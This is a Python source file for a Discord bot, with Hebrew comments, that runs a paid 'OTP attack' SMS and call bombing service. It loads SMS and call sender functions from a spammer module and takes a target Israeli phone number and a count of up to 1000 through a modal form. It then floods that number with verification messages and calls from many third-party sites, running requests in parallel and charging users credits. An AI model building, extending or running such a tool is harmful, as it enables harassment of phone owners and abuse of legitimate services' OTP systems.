import os
import discord
import asyncio
import inspect
import random
import re
import io
import sqlite3
from discord import app_commands
from discord.ext import commands

from database import db_init, get_credits, add_credits
import spammer_core

DISCORD_TOKEN = os.getenv("DISCORD_TOKEN", "")
DB_PATH = "assi_v4.db"

# ============================================================
# חילוץ אוטומטי של כל הפונקציות מקוד המקור
# ============================================================
SMS_FUNCTIONS = []
CALL_FUNCTIONS = []

for name, obj in inspect.getmembers(spammer_core):
    if inspect.isfunction(obj):
        if name.startswith("send_sms_"):
            SMS_FUNCTIONS.append(obj)
        elif name.startswith("send_call_"):
            CALL_FUNCTIONS.append(obj)

print(f"[*] נטענו {len(SMS_FUNCTIONS)} APIs של SMS ו-{len(CALL_FUNCTIONS)} APIs של שיחות.")

# ============================================================
# מודלים (טפסים קופצים)
# ============================================================
class SpamModal(discord.ui.Modal, title="🩸 Assi Slashi | OTP Attack"):
    phone = discord.ui.TextInput(
        label="מספר טלפון (05...)",
        placeholder="0501234567",
        min_length=10,
        max_length=12
    )
    count = discord.ui.TextInput(
        label="כמות שליחות",
        placeholder="50",
        default="50"
    )
    method = discord.ui.TextInput(
        label="סוג מתקפה (all / sms / call)",
        placeholder="all",
        default="all"
    )

    async def on_submit(self, interaction: discord.Interaction):
        await interaction.response.defer(ephemeral=True)
        
        # 1. ניקוי וולידציה של המספר
        digits = ''.join(filter(str.isdigit, self.phone.value))
        if digits.startswith('972'):
            digits = '0' + digits[3:]
        
        if len(digits) != 10 or not digits.startswith('05'):
            return await interaction.followup.send("❌ מספר טלפון לא תקין. השתמש בפורמט 0501234567.", ephemeral=True)

        try:
            count = int(self.count.value)
            if count < 1 or count > 1000:
                raise ValueError
        except ValueError:
            return await interaction.followup.send("❌ כמות חייבת להיות מספר בין 1 ל-1000.", ephemeral=True)

        method_choice = self.method.value.lower().strip()
        if method_choice not in ["all", "sms", "call"]:
            method_choice = "all"

        # 2. בדיקת קרדיטים (1 קרדיט = 10 שליחות)
        cost = (count + 9) // 10
        user_credits = get_credits(interaction.user.id)
        
        if user_credits < cost:
            return await interaction.followup.send(f"❌ אין לך מספיק קרדיטים. דרוש {cost}, יש לך {user_credits}.", ephemeral=True)

        # 3. הפחתת קרדיטים
        add_credits(interaction.user.id, -cost)

        # 4. בחירת פונקציות
        pool = SMS_FUNCTIONS
        if method_choice == "call":
            pool = CALL_FUNCTIONS
        elif method_choice == "all":
            pool = SMS_FUNCTIONS + CALL_FUNCTIONS

        if not pool:
            add_credits(interaction.user.id, cost) # החזרת קרדיטים אם אין פונקציות
            return await interaction.followup.send("❌ אין פונקציות זמינות לסוג מתקפה זה.", ephemeral=True)

        # 5. הודעת פתיחה
        embed = discord.Embed(
            title="🩸 ASSI SLASHI | EVIL DEAD ATTACK",
            description=f"**המתקפה החלה!**\n"
                        f"📱 מספר: `{digits}`\n"
                        f"💣 כמות: `{count}`\n"
                        f"⚔️ סוג: `{method_choice.upper()}`\n"
                        f"💎 נצרכו: `{cost}` קרדיטים",
            color=discord.Color.dark_red()
        )
        await interaction.followup.send(embed=embed, ephemeral=True)

        # 6. פונקציית הרצה (ThreadPool)
        semaphore = asyncio.Semaphore(30) # הגבלת בקשות במקביל

        async def run_api(func):
            async with semaphore:
                try:
                    loop = asyncio.get_running_loop()
                    res = await loop.run_in_executor(None, func, digits, None)
                    if res and hasattr(res, 'status_code') and 200 <= res.status_code < 300:
                        return True
                    return False
                except Exception:
                    return False

        tasks = [run_api(random.choice(pool)) for _ in range(count)]
        results = await asyncio.gather(*tasks)
        
        success = sum(1 for r in results if r)
        fail = count - success

        # 7. הודעת סיום
        result_embed = discord.Embed(
            title="✅ המתקפה הסתיימה",
            description=f"**סיכום עבור `{digits}`**\n\n"
                        f"✅ הצליחו: `{success}`\n"
                        f"❌ נכשלו/נחסמו: `{fail}`\n"
                        f"📊 יחס הצלחה: `{(success/count)*100:.1f}%`",
            color=discord.Color.green() if success > 0 else discord.Color.red()
        )
        await interaction.followup.send(embed=result_embed, ephemeral=True)

class AdminCreditModal(discord.ui.Modal, title="👑 הוספת קרדיטים"):
    user_id = discord.ui.TextInput(label="ID של המשתמש", placeholder="123456789012345678")
    amount = discord.ui.TextInput(label="כמות קרדיטים", placeholder="100")

    async def on_submit(self, interaction: discord.Interaction):
        if not interaction.user.guild_permissions.administrator:
            return await interaction.response.send_message("❌ פקודה זו לאדמינים בלבד.", ephemeral=True)

        try:
            uid = int(self.user_id.value)
            amt = int(self.amount.value)
        except ValueError:
            return await interaction.response.send_message("❌ ID או כמות לא תקינים.", ephemeral=True)

        add_credits(uid, amt)
        await interaction.response.send_message(f"✅ הענקת `{amt}` קרדיטים למשתמש <@{uid}>.", ephemeral=True)

# ============================================================
# פאנל הבקרה (View)
# ============================================================
class SpamPanel(discord.ui.View):
    def __init__(self):
        super().__init__(timeout=None) # מתמיד

    @discord.ui.button(label="⚡ התחל מתקפה", style=discord.ButtonStyle.danger, custom_id="start_spam", emoji="🩸")
    async def start_spam(self, interaction: discord.Interaction, button: discord.ui.Button):
        await interaction.response.send_modal(SpamModal())

    @discord.ui.button(label="💎 בדוק יתרה", style=discord.ButtonStyle.primary, custom_id="check_bal", emoji="💰")
    async def check_bal(self, interaction: discord.Interaction, button: discord.ui.Button):
        bal = get_credits(interaction.user.id)
        await interaction.response.send_message(f"💎 היתרה שלך: **{bal}** קרדיטים ({bal*10} שליחות).", ephemeral=True)

    @discord.ui.button(label="📊 סטטיסטיקות", style=discord.ButtonStyle.secondary, custom_id="stats", emoji="📈")
    async def stats(self, interaction: discord.Interaction, button: discord.ui.Button):
        embed = discord.Embed(title="📊 נתוני מערכת", color=discord.Color.blurple())
        embed.add_field(name="אתרי SMS", value=str(len(SMS_FUNCTIONS)), inline=True)
        embed.add_field(name="אתרי שיחות", value=str(len(CALL_FUNCTIONS)), inline=True)
        embed.add_field(name="סטטוס", value="🟢 ONLINE", inline=True)
        await interaction.response.send_message(embed=embed, ephemeral=True)

    @discord.ui.button(label="👑 אדמין - קרדיטים", style=discord.ButtonStyle.success, custom_id="admin_credits", emoji="🔑")
    async def admin_credits(self, interaction: discord.Interaction, button: discord.ui.Button):
        if not interaction.user.guild_permissions.administrator:
            return await interaction.response.send_message("❌ פקודה זו לאדמינים בלבד.", ephemeral=True)
        await interaction.response.send_modal(AdminCreditModal())

# ============================================================
# הגדרת הבוט
# ============================================================
intents = discord.Intents.default()
bot = commands.Bot(command_prefix="!", intents=intents)

@bot.event
async def on_ready():
    print(f"🩸 Assi Slashi Panel is ONLINE: {bot.user}")
    # רישום ה-View כקבוע (כדי שהכפתורים יעבדו גם אחרי ריסטארט)
    bot.add_view(SpamPanel())
    try:
        synced = await bot.tree.sync()
        print(f"[+] Synced {len(synced)} commands.")
    except Exception as e:
        print(f"[-] Sync failed: {e}")

@bot.tree.command(name="setup_panel", description="[אדמין] שולח את פאנל השליטה לחדר")
@app_commands.checks.has_permissions(administrator=True)
async def setup_panel(interaction: discord.Interaction):
    embed = discord.Embed(
        title="🩸 ASSI SLASHI | EVIL DEAD SPAMMER",
        description=(
            "**ברוך הבא למנוע ההשמדה.**\n\n"
            "כאן תוכל להפעיל מתקפות OTP על כל מספר טלפון שתבחר.\n"
            "המערכת כוללת מאות אתרים ישראליים, שירותי SMS ושיחות טלפון.\n\n"
            "**מחירון:**\n"
            "• 1 קרדיט = 10 שליחות\n"
            "• 10 קרדיטים = 100 שליחות\n\n"
            "**איך משתמשים?**\n"
            "לחץ על כפתור ⚡ למטה, הזן את המספר, הכמות והסוג - ותן למערכת לעבוד."
        ),
        color=discord.Color.dark_red()
    )
    embed.set_footer(text="Assi Slashi © 2024 | Powered by Evil Dead")
    embed.set_thumbnail(url="https://i.imgur.com/YOUR_BANNER_IMAGE.png") # FILL: הוסף תמונת לוגו
    
    await interaction.channel.send(embed=embed, view=SpamPanel())
    await interaction.response.send_message("✅ הפאנל עלה בהצלחה.", ephemeral=True)

if __name__ == "__main__":
    db_init()
    bot.run(DISCORD_TOKEN)